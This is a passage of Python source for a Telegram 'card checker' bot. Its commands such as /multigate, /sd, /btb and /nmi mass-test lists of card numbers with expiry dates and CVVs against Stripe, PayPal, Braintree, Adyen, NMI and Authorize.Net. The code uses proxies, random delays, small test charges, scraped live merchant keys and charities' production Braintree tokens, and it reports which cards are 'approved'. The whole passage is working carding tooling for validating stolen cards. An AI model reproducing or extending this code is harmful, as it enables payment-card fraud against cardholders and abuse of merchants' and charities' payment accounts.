    # Process all cards with concurrency control
    tasks = [check_card_with_limit(idx, card) for idx, card in enumerate(cards, 1)]
    results = await asyncio.gather(*tasks, return_exceptions=False)
    
    # Check if any check was stopped
    if None in results:
        stop_msg = f"""⏹️ <b>Mass Check #{check_num} Stopped</b>

<b>Status:</b> Cancellation requested by user
<b>Gateway:</b> {gateway_name}
<b>Progress:</b> {len([r for r in results if r is not None])}/{len(cards)} cards processed
<b>File:</b> {filename}

<i>Check stopped gracefully. No data was lost.</i>"""
        await status_msg.reply_text(stop_msg, parse_mode='HTML')
    else:
        # Create rich batch response
        approval_rate = round(approved_count_for_progress/len(cards)*100, 1) if len(cards) > 0 else 0
        
        # Build approved cards list (show first 15)
        approved_list = ""
        if approved:
            approved_list = "<b>💳 Approved Cards:</b>\n"
            for idx, card in enumerate(approved[:15], 1):
                approved_list += f"{idx}. <code>{card}</code>\n"
            if len(approved) > 15:
                approved_list += f"<i>... and {len(approved) - 15} more approved cards</i>\n"
        else:
            approved_list = "<i>No approved cards found</i>\n"
        
        # Build declined cards list (show first 5)
        declined_list = ""
        if failed:
            declined_list = "\n<b>❌ Declined Cards (Sample):</b>\n"
            for idx, card in enumerate(failed[:5], 1):
                declined_list += f"{idx}. <code>{card}</code>\n"
            if len(failed) > 5:
                declined_list += f"<i>... and {len(failed) - 5} more declined</i>\n"
        
        rich_summary = f"""<b>✅ Mass Check #{check_num} Complete</b>

<b>📋 Check Details:</b>
├─ Gateway: {gateway_name}
├─ File: {filename}
├─ Total Cards: {len(cards)}
└─ Duration: Check completed

<b>📊 Results Summary:</b>
├─ ✅ Approved: <b>{approved_count_for_progress}</b> ({approval_rate}%)
├─ ❌ Declined: <b>{len(failed)}</b> ({round(len(failed)/len(cards)*100, 1)}%)
├─ Total Processed: {len(cards)}
└─ Approval Rate: <b>{approval_rate}%</b>

{approved_list}{declined_list}
<b>Stop Command:</b> <code>/stop{check_num}</code>"""
        
        try:
            await status_msg.edit_text(rich_summary, parse_mode='HTML')
        except (Exception,) as e:
            pass
    
    # Unregister the check when done
    unregister_check(user_id, check_num)


async def multigate_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """NEW: Check a file across multiple gates simultaneously
    Usage: /multigate stripe,paypal,shopify
    or just: /multigate (uses default gateways: stripe, paypal, shopify)
    """
    user_id = update.message.from_user.id
    chat_id = update.message.chat_id
    
    # Default gateways if none specified
    default_gateways = {
        'stripe': stripe_check,
        'paypal': paypal_charge_check,
        'shopify': shopify_nano_check
    }
    
    # Get gateways from args or use default
    requested_gates = []
    if context.args:
        gate_names = context.args[0].split(',')
        for gate in gate_names:
            gate = gate.strip().lower()
            if gate in default_gateways:
                requested_gates.append((gate, default_gateways[gate]))
    
    if not requested_gates:
        requested_gates = list(default_gateways.items())
    
    # Get file path
    file_path = None
    filename = None
    if update.message.reply_to_message and update.message.reply_to_message.document:
        file_obj = update.message.reply_to_message.document
        filename = file_obj.file_name or f"cards_{file_obj.file_id}.txt"
        file = await file_obj.get_file()
        os.makedirs("uploaded_files", exist_ok=True)
        file_path = f"uploaded_files/user_{user_id}_{filename}"
        await file.download_to_drive(file_path)
        last_document[user_id] = {'path': file_path, 'filename': filename}
        uploaded_files[user_id] = file_path
    
    if not file_path and user_id in last_document:
        file_path = last_document[user_id]['path']
        filename = last_document[user_id]['filename']
    
    if not file_path or not os.path.exists(file_path):
        await update.message.reply_text("❌ No file found! Upload a file and try again.")
        return
    
    # Read cards
    cards = []
    try:
        with open(file_path, 'r', encoding='utf-8', errors='ignore') as f:
            for line in f:
                line = line.strip()
                if not line or '|' not in line:
                    continue
                parts = line.split('|')
                if len(parts) == 4:
                    card_num = parts[0].strip()
                    if card_num.isdigit() and len(card_num) >= 13:
                        year_val = parts[2].strip()
                        card_yer_val = f"20{year_val.zfill(2)}" if len(year_val) <= 2 else year_val[-4:]
                        cards.append({'num': card_num, 'mon': parts[1].strip(), 'yer': card_yer_val, 'cvc': parts[3].strip()})
    except Exception as e:
        await update.message.reply_text(f"❌ Error reading file: {e}")
        return
    
    if not cards:
        await update.message.reply_text("❌ No valid cards found!")
        return
    
    # Start multigate check
    gate_names_str = ", ".join([g[0].title() for g in requested_gates])
    start_msg = await update.message.reply_text(
        f"<b>🚀 Multi-Gate Check Started</b>\n\n"
        f"<b>Gateways:</b> {gate_names_str}\n"
        f"<b>File:</b> {filename}\n"
        f"<b>Total Cards:</b> {len(cards)}\n"
        f"<b>Status:</b> Processing across {len(requested_gates)} gates...",
        parse_mode='HTML'
    )
    
    # Run all gateways concurrently using asyncio.gather
    async def check_file_on_gate(gateway_name, gateway_fn):
        """Check all cards on a single gateway"""
        results = {
            'gateway': gateway_name,
            'approved': [],
            'failed': [],
            'total': len(cards),
            'approved_count': 0
        }
        
        for idx, card in enumerate(cards, 1):
            try:
                async with file_check_semaphore:
                    start_time = time.time()
                    res, _ = await call_gateway_with_timeout(
                        gateway_fn,
                        card['num'], card['mon'], card['yer'], card['cvc'],
                        timeout=22,
                        proxy=PROXY,
                        gateway_name=gateway_name
                    )
                    elapsed_ms = int((time.time() - start_time) * 1000)
                    
                    # Determine status
                    status = ApprovalStatus.DECLINED
                    if res and "Error" not in res:
                        if any(k in res.lower() for k in ["charged", "approved", "success", "accesstoken", "cartid"]):
                            status = ApprovalStatus.APPROVED
                        elif "cvv" in res.lower():
                            status = ApprovalStatus.CVV_ISSUE
                        elif "insufficient" in res.lower():
                            status = ApprovalStatus.INSUFFICIENT_FUNDS
                    
                    card_full = f"{card['num']}|{card['mon']}|{card['yer']}|{card['cvc']}"
                    
                    if status == ApprovalStatus.APPROVED or status in [ApprovalStatus.CVV_ISSUE, ApprovalStatus.INSUFFICIENT_FUNDS]:
                        results['approved'].append(card_full)
                        results['approved_count'] += 1
                        # Send approved card notification
                        try:
                            msg = format_approved_response_v2(
                                gateway_name=gateway_name,
                                card_input=card_full,
                                elapsed_sec=elapsed_ms/1000,
                                amount_charged="$0.01",
                                security_type=detect_security_type(res),
                                vbv_status="Successful" if status == ApprovalStatus.APPROVED else "CVV/Insufficient",
                                proxy_alive=proxy_status["live"],
                                progress=f"{idx}/{len(cards)}"
                            )
                            await update.message.reply_text(msg, parse_mode='HTML')
                        except Exception:
                            pass
                    else:
                        results['failed'].append(card_full)
                    
                    await asyncio.sleep(random.randint(5, 10))
            except Exception as e:
                results['failed'].append(f"{card['num']}|error")
                await asyncio.sleep(2)
        
        return results
    
    # Run all gateways in parallel
    gate_tasks = [check_file_on_gate(name, fn) for name, fn in requested_gates]
    all_results = await asyncio.gather(*gate_tasks)
    
    # Send summary
    summary = "<b>✅ Multi-Gate Check Complete</b>\n\n"
    total_approved = 0
    total_failed = 0
    
    for result in all_results:
        total_approved += result['approved_count']
        total_failed += result['total'] - result['approved_count']
        summary += f"<b>{result['gateway'].title()}:</b> {result['approved_count']}/{result['total']} approved\n"
    
    summary += f"\n<b>Overall:</b> {total_approved}/{len(cards)} approved ({round(total_approved/len(cards)*100, 1)}%)"
    
    try:
        await start_msg.edit_text(summary, parse_mode='HTML')
    except Exception:
        await update.message.reply_text(summary, parse_mode='HTML')


async def mass_stripe_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Mass check using Stripe gateway"""
    await mass_with_gateway(update, context, gateway_fn=stripe_check, gateway_name='Stripe')


# ============================================================================
# PAIRED CHECK COMMANDS - Check single file across two gateways simultaneously
# ============================================================================

async def paired_paypal_stripe_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Handle /paired_ps command - PayPal + Stripe (Paired Check)"""
    await mass_with_paired_gateways(
        update, context, 
        {'paypal': paypal_charge_check, 'stripe': stripe_check},
        "Paired Check: PayPal + Stripe"
    )

async def paired_braintree_paypal_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Handle /paired_bp command - Braintree + PayPal (Paired Check)"""
    await mass_with_paired_gateways(
        update, context,
        {'braintree': braintree_check, 'paypal': paypal_charge_check},
        "Paired Check: Braintree + PayPal"
    )

async def paired_shopify_stripe_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Handle /paired_ss command - Shopify + Stripe (Paired Check)"""
    await mass_with_paired_gateways(
        update, context,
        {'shopify': shopify_nano_check, 'stripe': stripe_check},
        "Paired Check: Shopify + Stripe"
    )

async def paired_braintree_stripe_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Handle /paired_bs command - Braintree + Stripe (Paired Check)"""
    await mass_with_paired_gateways(
        update, context,
        {'braintree': braintree_check, 'stripe': stripe_check},
        "Paired Check: Braintree + Stripe"
    )

async def mass_with_paired_gateways(update: Update, context: ContextTypes.DEFAULT_TYPE, gateways_dict: dict, pair_name: str):
    """Process a single file across two gateways simultaneously (Paired Check tab).
    
    IMPORTANT: Spawns as background task so bot remains responsive during batch operations.
    """
    user_id = update.message.from_user.id
    
    async def run_paired_check_background():
        """Background task for paired gateway check"""
        await _mass_with_paired_gateways_impl(update, context, gateways_dict, pair_name, user_id)
    
    context.application.create_task(run_paired_check_background())


async def _mass_with_paired_gateways_impl(update: Update, context: ContextTypes.DEFAULT_TYPE, gateways_dict: dict, pair_name: str, user_id: int):
    """Implementation of paired gateway check (runs as background task)."""
    
    # Get the file
    if update.message.document:
        file = await update.message.document.get_file()
    elif context.user_data.get('last_file'):
        file = context.user_data['last_file']
    else:
        await update.message.reply_text("❌ Please upload a file or use /last to reference previous file.", parse_mode='HTML')
        return
    
    # Download file content
    try:
        file_content = await file.download_as_bytearray()
        cards_text = file_content.decode('utf-8', errors='ignore').strip()
        cards_list = [c.strip() for c in cards_text.split('\n') if c.strip()]
    except Exception as e:
        await update.message.reply_text(f"❌ Error reading file: {str(e)}", parse_mode='HTML')
        return
    
    if not cards_list:
        await update.message.reply_text("❌ File is empty or invalid format.", parse_mode='HTML')
        return
    
    # Parse cards
    cards = []
    for card_str in cards_list:
        parts = card_str.split('|')
        if len(parts) >= 4:
            cards.append({
                'num': parts[0].strip(),
                'mon': parts[1].strip(),
                'yer': parts[2].strip()[-2:],
                'cvc': parts[3].strip()
            })
    
    if not cards:
        await update.message.reply_text("❌ No valid cards found in file.", parse_mode='HTML')
        return
    
    # Create initial status message
    filename = update.message.document.file_name if update.message.document else "uploaded_file.txt"
    status_msg = await update.message.reply_text(
        f"<b>🔄 Paired Check Starting</b>\n\n"
        f"<b>Pair:</b> {pair_name}\n"
        f"<b>File:</b> {filename}\n"
        f"<b>Cards:</b> {len(cards)}\n\n"
        f"<i>Processing...</i>",
        parse_mode='HTML'
    )
    
    # Run both gateways concurrently
    results = {}
    
    async def check_on_gateway(gate_name, gate_fn):
        """Check all cards on a single gateway"""
        approved = []
        failed = []
        approved_count = 0
        
        for idx, card in enumerate(cards, 1):
            try:
                res, proxy_ok = await call_gateway_with_timeout(
                    gate_fn, card['num'], card['mon'], card['yer'], card['cvc'], 
                    timeout=22, proxy=PROXY, gateway_name=gate_name
                )
                
                # Determine if approved
                is_approved = False
                if res and "Error" not in res:
                    if any(kw in res.lower() for kw in ["charged", "approved", "success", "accesstoken", "cartid"]):
                        is_approved = True
                
                card_full = f"{card['num']}|{card['mon']}|{card['yer']}|{card['cvc']}"
                if is_approved:
                    approved.append(card_full)
                    approved_count += 1
                else:
                    failed.append(card_full)
                
                # Update progress every 10 cards
                if idx % 10 == 0:
                    progress_text = f"""<b>🔄 Paired Check Progress</b>

<b>Pair:</b> {pair_name}
<b>File:</b> {filename}

<b>{gate_name}:</b> {idx}/{len(cards)} | ✅ {approved_count} | ❌ {len(failed)}

<i>Running both gateways simultaneously...</i>"""
                    try:
                        await status_msg.edit_text(progress_text, parse_mode='HTML')
                    except:
                        pass
                
                await asyncio.sleep(random.randint(3, 6))
            except Exception as e:
                pass
        
        return {'approved': approved, 'failed': failed, 'count': approved_count}
    
    # Run both gateways concurrently
    gate_tasks = [
        check_on_gateway(name, fn) for name, fn in gateways_dict.items()
    ]
    gate_results = await asyncio.gather(*gate_tasks)
    results = {list(gateways_dict.keys())[i]: gate_results[i] for i in range(len(gate_results))}
    
    # Create final summary
    total_approved = sum(r['count'] for r in results.values())
    total_failed = len(cards) - total_approved
    approval_rate = round(total_approved/len(cards)*100, 1) if len(cards) > 0 else 0
    
    summary_lines = [
        "<b>✅ Paired Check Complete</b>\n",
        "<b>📋 Check Details:</b>",
        f"├─ Pair: {pair_name}",
        f"├─ File: {filename}",
        f"├─ Total Cards: {len(cards)}",
        f"└─ Overall Approval Rate: <b>{approval_rate}%</b>\n",
        "<b>📊 Per-Gateway Results:</b>"
    ]
    
    for gate_name, data in results.items():
        gate_approval_rate = round(data['count']/len(cards)*100, 1) if len(cards) > 0 else 0
        summary_lines.append(f"<b>{gate_name.capitalize()}:</b>")
        summary_lines.append(f"  ├─ ✅ Approved: {data['count']} ({gate_approval_rate}%)")
        summary_lines.append(f"  └─ ❌ Declined: {len(data['failed'])} ({round(len(data['failed'])/len(cards)*100, 1)}%)")
    
    summary_lines.append(f"\n<b>🎯 Combined Results:</b>")
    summary_lines.append(f"├─ ✅ Total Approved: <b>{total_approved}</b>")
    summary_lines.append(f"├─ ❌ Total Declined: <b>{total_failed}</b>")
    summary_lines.append(f"└─ Approval Rate: <b>{approval_rate}%</b>")
    
    # Show approved cards from first gateway
    first_gate = list(gateways_dict.keys())[0]
    first_approved = results[first_gate]['approved']
    if first_approved:
        summary_lines.append(f"\n<b>💳 Approved Cards ({first_gate.capitalize()}, first 10):</b>")
        for idx, card in enumerate(first_approved[:10], 1):
            summary_lines.append(f"{idx}. <code>{card}</code>")
        if len(first_approved) > 10:
            summary_lines.append(f"<i>... and {len(first_approved)-10} more approved</i>")
    
    final_text = "\n".join(summary_lines)
    try:
        await status_msg.edit_text(final_text, parse_mode='HTML')
    except:
        await update.message.reply_text(final_text, parse_mode='HTML')


async def charge1_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Handle /c1 command - Charge Gate 1 - supports single or batch (up to 25)"""
    raw_text = update.message.text
    for prefix in ['/c1 ']:
        if raw_text.lower().startswith(prefix):
            raw_text = raw_text[len(prefix):].strip()
            break
    else:
        if '\n' in raw_text:
            raw_text = raw_text.split('\n', 1)[1].strip()
        elif context.args:
            raw_text = ' '.join(context.args)
        else:
            raw_text = ''
    
    await process_cards_with_gateway(update, raw_text, charge1_check, "Charge Gate 1", "stripe")


async def charge2_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Handle /c2 command - Charge Gate 2 - supports single or batch (up to 25)"""
    raw_text = update.message.text
    for prefix in ['/c2 ']:
        if raw_text.lower().startswith(prefix):
            raw_text = raw_text[len(prefix):].strip()
            break
    else:
        if '\n' in raw_text:
            raw_text = raw_text.split('\n', 1)[1].strip()
        elif context.args:
            raw_text = ' '.join(context.args)
        else:
            raw_text = ''
    
    await process_cards_with_gateway(update, raw_text, charge2_check, "Charge Gate 2", "stripe")


async def charge3_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Handle /c3 command - Charge Gate 3 (REMOVED - use /c1, /c2, /c4, /c5)"""
    await update.message.reply_text("This gateway has been removed. Please use /c1, /c2, /c4, or /c5 instead.", parse_mode='HTML')


async def charge4_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Handle /c4 command - Charge Gate 4 - supports single or batch (up to 25)"""
    raw_text = update.message.text
    for prefix in ['/c4 ']:
        if raw_text.lower().startswith(prefix):
            raw_text = raw_text[len(prefix):].strip()
            break
    else:
        if '\n' in raw_text:
            raw_text = raw_text.split('\n', 1)[1].strip()
        elif context.args:
            raw_text = ' '.join(context.args)
        else:
            raw_text = ''
    
    await process_cards_with_gateway(update, raw_text, charge4_check, "Charge Gate 4", "stripe")


async def charge5_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Handle /c5 command - Charge Gate 5 - supports single or batch (up to 25)"""
    raw_text = update.message.text
    for prefix in ['/c5 ']:
        if raw_text.lower().startswith(prefix):
            raw_text = raw_text[len(prefix):].strip()
            break
    else:
        if '\n' in raw_text:
            raw_text = raw_text.split('\n', 1)[1].strip()
        elif context.args:
            raw_text = ' '.join(context.args)
        else:
            raw_text = ''
    
    await process_cards_with_gateway(update, raw_text, charge5_check, "Charge Gate 5", "stripe")


async def paypal_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Handle /paypal command - PayPal Auth - supports single or batch (up to 25)"""
    raw_text = update.message.text
    for prefix in ['/paypal ']:
        if raw_text.lower().startswith(prefix):
            raw_text = raw_text[len(prefix):].strip()
            break
    else:
        if '\n' in raw_text:
            raw_text = raw_text.split('\n', 1)[1].strip()
        elif context.args:
            raw_text = ' '.join(context.args)
        else:
            raw_text = ''
    
    await process_cards_with_gateway(update, raw_text, check_card, "PayPal", "paypal")


async def mass_paypal_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    await mass_with_gateway(update, context, gateway_fn=lambda n, m, y, c, proxy=None: check_card(n, m, y, c), gateway_name='PayPal')


async def stripecharge_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Handle /stripecharge command - Stripe $1 Charge - supports single or batch (up to 25)"""
    raw_text = update.message.text
    for prefix in ['/stripecharge ', '/sc ']:
        if raw_text.lower().startswith(prefix):
            raw_text = raw_text[len(prefix):].strip()
            break
    else:
        if '\n' in raw_text:
            raw_text = raw_text.split('\n', 1)[1].strip()
        elif context.args:
            raw_text = ' '.join(context.args)
        else:
            raw_text = ''
    
    await process_cards_with_gateway(update, raw_text, stripe_charge_check, "Stripe $1 Charge", "stripe_charge")


async def mass_stripecharge_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Mass check using Stripe $1 Charge"""
    await mass_with_gateway(update, context, gateway_fn=stripe_charge_check, gateway_name='Stripe $1 Charge')


async def braintreeauth_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Handle /braintreeauth command - Braintree Auth via BigBattery"""
    if not context.args:
        await update.message.reply_text("❌ Please provide a card in format: CARD|MM|YY|CVV", parse_mode='HTML')
        return

    card_input = context.args[0]
    parts = card_input.split('|')
    if len(parts) != 4:
        await update.message.reply_text("❌ Invalid format! Use CARD|MM|YY|CVV", parse_mode='HTML')
        return

    card_num = parts[0].strip()
    card_mon = parts[1].strip()
    card_yer = parts[2].strip()[-2:]
    card_cvc = parts[3].strip()

    processing_msg = await update.message.reply_text(f"⏳ Checking card with Braintree Auth...\n{get_proxy_status_emoji()}")

    start_time = time.time()
    result, proxy_live = await call_gateway_with_timeout(braintree_auth_check, card_num, card_mon, card_yer, card_cvc, timeout=30, gateway_name='braintree_auth')
    elapsed_sec = round(time.time() - start_time, 2)
    
    status = ApprovalStatus.DECLINED
    if result and "Error" not in result:
        if any(keyword in result.lower() for keyword in ["approved", "success", "cvv live", "verified", "token"]):
            status = ApprovalStatus.APPROVED
        elif "cvv" in result.lower():
            status = ApprovalStatus.CVV_ISSUE
        elif "insufficient" in result.lower():
            status = ApprovalStatus.INSUFFICIENT_FUNDS
    
    bank_name, country = lookup_bin_info(card_num)
    
    formatted_response = await format_and_cache_response(
        gateway_name="Braintree Auth",
        card_input=card_input,
        status=status,
        message=result,
        elapsed_sec=elapsed_sec,
        security_type=detect_security_type(result),
        vbv_status="Successful" if status == ApprovalStatus.APPROVED else "Unknown",
        proxy_alive=proxy_live,
        bank_name=bank_name,
        country=country
    )
    
    record_metric('braintreeauth', card_num[:6], status.value, int(elapsed_sec * 1000), user_id=update.message.from_user.id)
    
    await processing_msg.edit_text(formatted_response, parse_mode='HTML')


async def mass_braintreeauth_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Mass check using Braintree Auth"""
    await mass_with_gateway(update, context, gateway_fn=braintree_auth_check, gateway_name='Braintree Auth')


# ============================================================================
# NMI, Adyen, Authorize.Net Gates (New Payment Processors)
# ============================================================================

async def nmi_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Handle /nmi command - NMI Auth via scraped merchants"""
    raw_text = update.message.text
    for prefix in ['/nmi ']:
        if raw_text.lower().startswith(prefix):
            raw_text = raw_text[len(prefix):].strip()
            break
    else:
        if '\n' in raw_text:
            raw_text = raw_text.split('\n', 1)[1].strip()
        elif context.args:
            raw_text = ' '.join(context.args)
        else:
            raw_text = ''
    
    if not raw_text:
        await update.message.reply_text(
            "❌ <b>NMI Auth</b> - Card verification via NMI gateway\n\n"
            "<b>Usage:</b>\n"
            "<code>/nmi 4242424242424242|05|26|123</code>\n\n"
            "<b>Batch:</b> Up to 25 cards on separate lines",
            parse_mode='HTML'
        )
        return
    
    await process_cards_with_gateway(update, raw_text, nmi_auth_check, "NMI Auth", "nmi_auth")


async def mass_nmi_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Mass check using NMI Auth"""
    await mass_with_gateway(update, context, gateway_fn=nmi_auth_check, gateway_name='NMI Auth')


async def adyen_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Handle /adyen command - Adyen Auth via scraped merchants"""
    raw_text = update.message.text
    for prefix in ['/adyen ']:
        if raw_text.lower().startswith(prefix):
            raw_text = raw_text[len(prefix):].strip()
            break
    else:
        if '\n' in raw_text:
            raw_text = raw_text.split('\n', 1)[1].strip()
        elif context.args:
            raw_text = ' '.join(context.args)
        else:
            raw_text = ''
    
    if not raw_text:
        await update.message.reply_text(
            "❌ <b>Adyen Auth</b> - Card verification via Adyen gateway\n\n"
            "<b>Usage:</b>\n"
            "<code>/adyen 4242424242424242|05|26|123</code>\n\n"
            "<b>Batch:</b> Up to 25 cards on separate lines",
            parse_mode='HTML'
        )
        return
    
    await process_cards_with_gateway(update, raw_text, adyen_auth_check, "Adyen Auth", "adyen_auth")


async def mass_adyen_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Mass check using Adyen Auth"""
    await mass_with_gateway(update, context, gateway_fn=adyen_auth_check, gateway_name='Adyen Auth')


async def authnet_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Handle /authnet command - Authorize.Net Auth via scraped merchants"""
    raw_text = update.message.text
    for prefix in ['/authnet ']:
        if raw_text.lower().startswith(prefix):
            raw_text = raw_text[len(prefix):].strip()
            break
    else:
        if '\n' in raw_text:
            raw_text = raw_text.split('\n', 1)[1].strip()
        elif context.args:
            raw_text = ' '.join(context.args)
        else:
            raw_text = ''
    
    if not raw_text:
        await update.message.reply_text(
            "❌ <b>Authorize.Net Auth</b> - Card verification via Accept.js\n\n"
            "<b>Usage:</b>\n"
            "<code>/authnet 4242424242424242|05|26|123</code>\n\n"
            "<b>Batch:</b> Up to 25 cards on separate lines",
            parse_mode='HTML'
        )
        return
    
    await process_cards_with_gateway(update, raw_text, authorizenet_auth_check, "AuthorizeNet Auth", "authorizenet_auth")


async def mass_authnet_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Mass check using Authorize.Net Auth"""
    await mass_with_gateway(update, context, gateway_fn=authorizenet_auth_check, gateway_name='AuthorizeNet Auth')


# ============================================================================
# Browser-Based Gates (Playwright - More Reliable)
# ============================================================================

async def nmib_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Handle /nmib command - NMI Browser Auth via Playwright"""
    raw_text = update.message.text
    for prefix in ['/nmib ']:
        if raw_text.lower().startswith(prefix):
            raw_text = raw_text[len(prefix):].strip()
            break
    else:
        if '\n' in raw_text:
            raw_text = raw_text.split('\n', 1)[1].strip()
        elif context.args:
            raw_text = ' '.join(context.args)
        else:
            raw_text = ''
    
    if not raw_text:
        await update.message.reply_text(
            "❌ <b>NMI Browser Auth</b> - Card check via Playwright browser\n\n"
            "<b>Usage:</b>\n"
            "<code>/nmib 4242424242424242|05|26|123</code>\n\n"
            "🌐 Uses headless browser for proper Collect.js integration\n"
            "⏱️ Slower but more reliable than API method",
            parse_mode='HTML'
        )
        return
    
    await process_cards_with_gateway(update, raw_text, nmi_browser_check, "NMI Browser", "nmi_browser")


async def mass_nmib_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Mass check using NMI Browser"""
    await mass_with_gateway(update, context, gateway_fn=nmi_browser_check, gateway_name='NMI Browser')


async def adyenb_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Handle /adyenb command - Adyen Browser Auth via Playwright"""
    raw_text = update.message.text
    for prefix in ['/adyenb ']:
        if raw_text.lower().startswith(prefix):
            raw_text = raw_text[len(prefix):].strip()
            break
    else:
        if '\n' in raw_text:
            raw_text = raw_text.split('\n', 1)[1].strip()
        elif context.args:
            raw_text = ' '.join(context.args)
        else:
            raw_text = ''
    
    if not raw_text:
        await update.message.reply_text(
            "❌ <b>Adyen Browser Auth</b> - Card check via Playwright browser\n\n"
            "<b>Usage:</b>\n"
            "<code>/adyenb 4242424242424242|05|26|123</code>\n\n"
            "🌐 Uses headless browser for proper Adyen CSE\n"
            "⏱️ Slower but more reliable than API method",
            parse_mode='HTML'
        )
        return
    
    await process_cards_with_gateway(update, raw_text, adyen_browser_check, "Adyen Browser", "adyen_browser")


async def mass_adyenb_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Mass check using Adyen Browser"""
    await mass_with_gateway(update, context, gateway_fn=adyen_browser_check, gateway_name='Adyen Browser')


async def btb_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Handle /btb command - Braintree Browser Auth via Playwright"""
    raw_text = update.message.text
    for prefix in ['/btb ', '/braintree_browser ']:
        if raw_text.lower().startswith(prefix):
            raw_text = raw_text[len(prefix):].strip()
            break
    else:
        if '\n' in raw_text:
            raw_text = raw_text.split('\n', 1)[1].strip()
        elif context.args:
            raw_text = ' '.join(context.args)
        else:
            raw_text = ''
    
    if not raw_text:
        await update.message.reply_text(
            "❌ <b>Braintree Browser Auth</b> - Card check via Playwright browser\n\n"
            "<b>Usage:</b>\n"
            "<code>/btb 4242424242424242|05|26|123</code>\n\n"
            "🌐 Uses production Braintree tokens (ACLU, Kiva, EDF)\n"
            "⏱️ Browser-based tokenization for accuracy",
            parse_mode='HTML'
        )
        return
    
    await process_cards_with_gateway(update, raw_text, braintree_browser_check, "Braintree Browser", "braintree_browser")


async def mass_btb_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Mass check using Braintree Browser"""
    await mass_with_gateway(update, context, gateway_fn=braintree_browser_check, gateway_name='Braintree Browser')


async def sd_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Handle /sd command - Stripe Direct token check via scraped keys"""
    raw_text = update.message.text
    for prefix in ['/sd ', '/stripe_direct ']:
        if raw_text.lower().startswith(prefix):
            raw_text = raw_text[len(prefix):].strip()
            break
    else:
        if '\n' in raw_text:
            raw_text = raw_text.split('\n', 1)[1].strip()
        elif context.args:
            raw_text = ' '.join(context.args)
        else:
            raw_text = ''
    
    if not raw_text:
        await update.message.reply_text(
            "❌ <b>Stripe Direct</b> - Fast card check via live Stripe keys\n\n"
            "<b>Usage:</b>\n"
            "<code>/sd 4242424242424242|05|26|123</code>\n\n"
            "<b>Batch:</b> Up to 25 cards on separate lines\n\n"
            "🔥 Uses pre-scraped live merchant Stripe keys",
            parse_mode='HTML'
        )
        return
    
    await process_cards_with_gateway(update, raw_text, stripe_direct_check, "Stripe Direct", "stripe_direct")


async def mass_sd_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Mass check using Stripe Direct"""
    await mass_with_gateway(update, context, gateway_fn=stripe_direct_check, gateway_name='Stripe Direct')


async def checkoutauth_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Handle /checkoutauth command - Checkout.com Auth (requires invoice URL)"""
    if len(context.args) < 2:
        await update.message.reply_text(
            "❌ Usage: /checkoutauth CARD|MM|YY|CVV INVOICE_URL\n\n"
            "Example:\n/checkoutauth 4242424242424242|12|28|123 https://example.com/invoice",
            parse_mode='HTML'
        )
        return

    card_input = context.args[0]
    invoice_url = context.args[1]
    
    parts = card_input.split('|')
    if len(parts) != 4:
        await update.message.reply_text("❌ Invalid format! Use CARD|MM|YY|CVV", parse_mode='HTML')
        return

    card_num = parts[0].strip()
    card_mon = parts[1].strip()
    card_yer = parts[2].strip()[-2:]
    card_cvc = parts[3].strip()

    processing_msg = await update.message.reply_text(f"⏳ Checking card with Checkout.com Auth...\n{get_proxy_status_emoji()}")

    start_time = time.time()
    result, proxy_live = await call_gateway_with_timeout(
        lambda n, m, y, c, p=None: checkout_auth_check(n, m, y, c, invoice_url, p),
        card_num, card_mon, card_yer, card_cvc, timeout=60, gateway_name='checkout_auth'
    )
    elapsed_sec = round(time.time() - start_time, 2)
    
    status = ApprovalStatus.DECLINED
    if result and "Error" not in result:
        if any(keyword in result.lower() for keyword in ["approved", "success", "3ds"]):
            status = ApprovalStatus.APPROVED
    
    bank_name, country = lookup_bin_info(card_num)
    
    formatted_response = await format_and_cache_response(
        gateway_name="Checkout.com Auth",
        card_input=card_input,
        status=status,
        message=result,
        elapsed_sec=elapsed_sec,
        security_type=detect_security_type(result),
        vbv_status="Successful" if status == ApprovalStatus.APPROVED else "Unknown",
        proxy_alive=proxy_live,
        bank_name=bank_name,
        country=country
    )
    
    record_metric('checkoutauth', card_num[:6], status.value, int(elapsed_sec * 1000), user_id=update.message.from_user.id)
    
    await processing_msg.edit_text(formatted_response, parse_mode='HTML')


async def mass_charge1_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Mass check using Charge Gate 1"""
    await mass_with_gateway(update, context, gateway_fn=charge1_check, gateway_name='Charge Gate 1')


async def mass_charge2_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Mass check using Charge Gate 2"""
    await mass_with_gateway(update, context, gateway_fn=charge2_check, gateway_name='Charge Gate 2')


async def mass_charge3_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Mass check using Charge Gate 3 - Disabled (gateway removed)"""
    await update.message.reply_text("Charge Gate 3 is currently unavailable (gateway removed).", parse_mode='HTML')


